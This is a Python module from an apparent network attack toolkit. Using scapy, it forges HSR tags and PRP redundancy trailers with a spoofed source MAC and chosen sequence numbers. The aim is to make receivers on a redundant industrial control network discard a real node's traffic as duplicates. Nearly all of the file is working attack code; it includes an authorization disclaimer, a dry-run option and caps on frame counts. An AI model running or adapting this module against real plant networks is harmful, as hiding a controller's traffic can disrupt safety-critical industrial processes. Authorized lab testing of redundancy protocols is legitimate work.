"""HSR / PRP redundancy abuse: forge HSR tags and PRP redundancy trailers on a redundant industrial network.

IEC 62439-3 defines two seamless redundancy protocols for control networks. HSR (High-availability Seamless
Redundancy) is a ring: a node puts an HSR tag on each frame and sends it to both ring ports; the receiver
identifies a frame by its source MAC and its sequence number, and discards a copy it has already seen. PRP
(Parallel Redundancy Protocol) sends each frame onto two LANs; each frame carries a redundancy control trailer
(RCT) at its end with a sequence number and a LAN identifier, and the receiver again discards duplicates by
sequence number. Neither protocol authenticates the tag or the trailer.

This module sends forged HSR-tagged frames (EtherType 0x892F) or PRP-trailered frames from the operator's port,
with the source MAC, sequence number and path or LAN identifier chosen by the operator. Two modes set the
sequence number:

- repeat: every frame uses the same sequence number. A receiver that already accepted that number from the
  claimed source discards the frame as a duplicate, which can hide the claimed node's traffic.
- advance: the sequence number rises by one per frame from a start value the operator chooses. A value that
  runs ahead of the node's real counter can make the receiver discard the node's real frames as duplicates or
  as out of window. The effect depends on the receiver's duplicate-discard window, which is not modelled here.

The module does not read the replies and does not know the ring or the LANs; the effect is seen on the
receivers and on the traffic the claimed node sends.

Frame layout, HSR: Ethernet II, EtherType 0x892F, then the HSR tag: path and LSDU size (2, path in the top
4 bits, LSDU size in the low 12 bits), sequence number (2), encapsulated EtherType (2); then the payload.
Frame layout, PRP: Ethernet II with the inner EtherType, the payload padded to the Ethernet minimum, then the
RCT: sequence number (2), LAN identifier (top 4 bits) and LSDU size (low 12 bits) (2), suffix (2).

Verified from sources: EtherType 0x892F; the HSR tag as 6 octets with a 4-bit path, a 12-bit LSDU size, a
16-bit sequence number and an encapsulated EtherType; duplicate identification by source MAC and sequence
number; the PRP RCT as 6 octets with a sequence number, a 4-bit LAN identifier, a 12-bit LSDU size and a suffix.

NOT verified against the standard text: the suffix value 0x88FB for the PRP trailer (taken from kernel source
comments), the LAN identifier values for LAN A and LAN B (the module defaults to 0xA), the exact definition of
the LSDU size (the module counts the bytes after the tag or trailer, padding included for PRP), and the padding
before the RCT (the module pads the payload to the Ethernet minimum so the trailer is the last field). The
module marks them.

Intended only for networks you own or are explicitly authorized to test. A forged redundancy frame can make a
controller discard a real node's traffic; run it only on a lab network.
"""

from __future__ import annotations

import struct
import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import Ether, sendp
from scapy.packet import Packet, Raw

from macabre.attacks.common import Runner, normalize_unicast_mac, read_interface_mac, run_command

ETHERTYPE_HSR = 0x892F
PRP_SUFFIX = 0x88FB                  # NOT verified in the standard text; taken from kernel source comments
MIN_FRAME_LENGTH = 60                # Ethernet minimum without FCS
ETHERNET_HEADER_LENGTH = 14
PRP_TRAILER_LENGTH = 6
MODES = ("repeat", "advance")
SCHEMES = ("hsr", "prp")
MAX_PAYLOAD = 1400
MAX_COUNT = 20
MIN_INTERVAL_SECONDS = 0.001
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class RedundancyConfig:
    iface: str                          # operator interface, on the redundant network under test
    scheme: str = "hsr"                 # "hsr" or "prp"
    source_mac: str = ""                # the node MAC claimed; empty = this interface's MAC
    destination: str = "ff:ff:ff:ff:ff:ff"
    path: int = 0                       # HSR path identifier, 0 to 15
    lan_id: int = 0xA                   # PRP LAN identifier, 0 to 15 (LAN A/B values NOT verified)
    sequence_start: int = 100           # first sequence number, 0 to 65535
    sequence_mode: str = "advance"      # "repeat" or "advance"
    inner_ethertype: int = 0x0800       # EtherType of the payload, 0x0600 to 0xFFFF, not 0x892F or 0x88FB
    payload: bytes = b"\x00\x01\x02\x03"  # 1 to 1400 octets
    count: int = 3                      # frames to send, 1 to 20
    interval: float = 0.5               # seconds between frames
    dry_run: bool = False               # build frames but do not send them

    def __post_init__(self) -> None:
        if self.scheme not in SCHEMES:
            raise ValueError("The scheme must be hsr or prp.")
        if self.sequence_mode not in MODES:
            raise ValueError("The sequence mode must be repeat or advance.")
        if len(bytes.fromhex(self.destination.replace(":", ""))) != 6:
            raise ValueError("The destination must be a 6-octet MAC address.")
        if self.source_mac:
            normalize_unicast_mac(self.source_mac)
        if not 0 <= self.path <= 0xF:
            raise ValueError("The HSR path must be between 0 and 15.")
        if not 0 <= self.lan_id <= 0xF:
            raise ValueError("The PRP LAN identifier must be between 0 and 15.")
        if not 0 <= self.sequence_start <= 0xFFFF:
            raise ValueError("The sequence number must be a 16-bit value.")
        if not 0x0600 <= self.inner_ethertype <= 0xFFFF or self.inner_ethertype in (ETHERTYPE_HSR, PRP_SUFFIX):
            raise ValueError("The inner EtherType must be 0x0600 to 0xFFFF, and not 0x892F or 0x88FB.")
        if not 1 <= len(self.payload) <= MAX_PAYLOAD:
            raise ValueError(f"The payload must be between 1 and {MAX_PAYLOAD} octets.")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not MIN_INTERVAL_SECONDS <= self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(
                f"The interval must be between {MIN_INTERVAL_SECONDS:g} and {MAX_INTERVAL_SECONDS:g} seconds."
            )


@dataclass
class RedundancyStats:
    frames: int = 0
    source_mac: str = ""
    status: str = ""


def build_hsr_frame(source_mac: str, destination: str, path: int, sequence: int, inner_ethertype: int,
                    payload: bytes) -> Packet:
    """Ethernet II frame with EtherType 0x892F, the 6-octet HSR tag and the payload.

    The LSDU size counts the encapsulated EtherType and the payload (NOT verified against the standard text).
    """
    lsdu = struct.pack(">H", inner_ethertype) + payload
    tag = struct.pack(">HHH", ((path & 0xF) << 12) | (len(lsdu) & 0x0FFF), sequence & 0xFFFF, inner_ethertype)
    return Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=ETHERTYPE_HSR) / Raw(
        load=tag + payload
    )


def build_prp_frame(source_mac: str, destination: str, lan_id: int, sequence: int, inner_ethertype: int,
                    payload: bytes) -> Packet:
    """Ethernet II frame with the inner EtherType, the payload padded to the Ethernet minimum, and the RCT.

    The LSDU size counts the padded payload (NOT verified against the standard text).
    """
    padding = max(0, MIN_FRAME_LENGTH - ETHERNET_HEADER_LENGTH - PRP_TRAILER_LENGTH - len(payload))
    padded = payload + b"\x00" * padding
    rct = struct.pack(">HHH", sequence & 0xFFFF, ((lan_id & 0xF) << 12) | (len(padded) & 0x0FFF), PRP_SUFFIX)
    return Ether(src=normalize_unicast_mac(source_mac), dst=destination, type=inner_ethertype) / Raw(
        load=padded + rct
    )


def redundancy_frames(config: RedundancyConfig, source_mac: str) -> list[Packet]:
    """The frames the run sends, in order, with the sequence numbers the mode chooses."""
    frames = []
    for i in range(config.count):
        sequence = config.sequence_start if config.sequence_mode == "repeat" else config.sequence_start + i
        if config.scheme == "hsr":
            frames.append(build_hsr_frame(source_mac, config.destination, config.path, sequence,
                                          config.inner_ethertype, config.payload))
        else:
            frames.append(build_prp_frame(source_mac, config.destination, config.lan_id, sequence,
                                          config.inner_ethertype, config.payload))
    return frames


def run_redundancy_abuse(
    config: RedundancyConfig,
    stop_event: threading.Event,
    on_progress: Callable[[RedundancyStats], None],
    run: Runner | None = None,
    send: Callable[..., Any] | None = None,
) -> RedundancyStats:
    """Send `count` forged HSR or PRP frames, one per interval, unless `stop_event` is set."""
    run = run or run_command
    send = send or sendp
    mac = normalize_unicast_mac(config.source_mac) if config.source_mac else read_interface_mac(config.iface, run)
    summary = (
        f"{config.count} {config.scheme.upper()} frame(s) claiming {mac}, sequence {config.sequence_mode} "
        f"from {config.sequence_start}"
    )

    if config.dry_run:
        stats = RedundancyStats(source_mac=mac, status=f"Dry run: would send {summary}. Nothing sent.")
        on_progress(replace(stats))
        return stats

    frames = redundancy_frames(config, mac)
    stats = RedundancyStats(source_mac=mac)
    for frame in frames:
        if stop_event.is_set():
            break
        send(frame, iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} of {config.count} requested frame(s) ({summary}). Check the receivers' duplicate "
        "counters and the claimed node's traffic; this module does not read the replies."
    )
    on_progress(replace(stats))
    return stats
